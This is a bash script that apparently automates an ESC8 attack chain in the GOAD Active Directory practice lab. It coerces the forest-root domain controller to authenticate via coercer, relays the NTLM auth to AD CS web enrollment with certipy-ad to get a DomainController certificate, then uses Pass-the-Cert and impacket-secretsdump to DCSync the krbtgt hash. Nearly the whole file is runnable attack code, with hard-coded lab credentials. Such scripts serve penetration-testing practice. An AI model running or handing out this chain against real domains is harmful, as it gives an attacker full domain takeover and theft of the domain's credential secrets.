#!/usr/bin/env bash
# ESC8 chain: coerce KINGSLANDING (sevenkingdoms forest root DC) to authenticate
# to us via PrinterBug, relay the NTLM auth to KINGSLANDING's own AD CS web
# enrollment endpoint (http://.../certsrv), request a DomainController-template
# certificate for KINGSLANDING$. Pass-the-Cert it to get a TGT for KINGSLANDING$,
# then DCSync sevenkingdoms.local for the forest-root krbtgt.

set -u

ATTACKER_IP=192.168.56.1
CA_URL="http://kingslanding.sevenkingdoms.local/certsrv/certfnsh.asp"
COERCED_TARGET="192.168.56.10"
COERCED_FQDN="kingslanding.sevenkingdoms.local"
LOOT=/home/kali/Desktop/GOAD-DOC/4.5_domain-dominance/_loot
TRIGGER_CRED="north.sevenkingdoms.local/jon.snow:iknownothing"   # any auth'd user

mkdir -p "$LOOT"
cd "$LOOT"
rm -f kingslanding.pfx kingslanding*.ccache

echo "[*] Step 1: launch certipy-ad relay (listener on ${ATTACKER_IP}:445)"
certipy-ad relay -target "${CA_URL}" -template DomainController \
  -ca SEVENKINGDOMS-CA -interface "${ATTACKER_IP}" -timeout 20 \
  > /tmp/certipy_relay.log 2>&1 &
RELAY_PID=$!
sleep 3
echo "[*] certipy-ad relay PID=${RELAY_PID}"
echo "[*] Listening for relay opportunities..."

echo
echo "[*] Step 2: coerce KINGSLANDING\$ to authenticate to ${ATTACKER_IP} (tries all methods)"
coercer coerce -t "${COERCED_TARGET}" -l "${ATTACKER_IP}" \
  -u jon.snow -p iknownothing -d north.sevenkingdoms.local \
  --auth-type smb --always-continue 2>&1 | tail -15

sleep 4
echo
echo "[*] Step 3: stop relay and inspect cert"
kill -INT "${RELAY_PID}" 2>/dev/null
sleep 1
grep -E "Received|HTTP Request|FAILED|saved" /tmp/certipy_relay.log | head -15

echo
echo "[*] Step 4: list pfx (if produced)"
ls -la "${LOOT}"/*.pfx 2>&1

echo
echo "[*] Step 5: Pass-the-Cert -> KINGSLANDING\$ TGT -> DCSync sevenkingdoms.local"
PFX=$(ls "${LOOT}"/*.pfx 2>/dev/null | head -1)
if [ -n "${PFX}" ]; then
  certipy-ad auth -pfx "${PFX}" -dc-ip 192.168.56.10 2>&1 | tail -10
  CCACHE=$(ls "${LOOT}"/*kingslanding*.ccache 2>/dev/null | head -1)
  [ -n "${CCACHE}" ] && export KRB5CCNAME="${CCACHE}" && \
    impacket-secretsdump -k -no-pass -dc-ip 192.168.56.10 -just-dc \
      -just-dc-user 'sevenkingdoms.local/krbtgt' \
      -outputfile "${LOOT}/dcsync_forest" \
      "kingslanding\$@kingslanding.sevenkingdoms.local"
fi
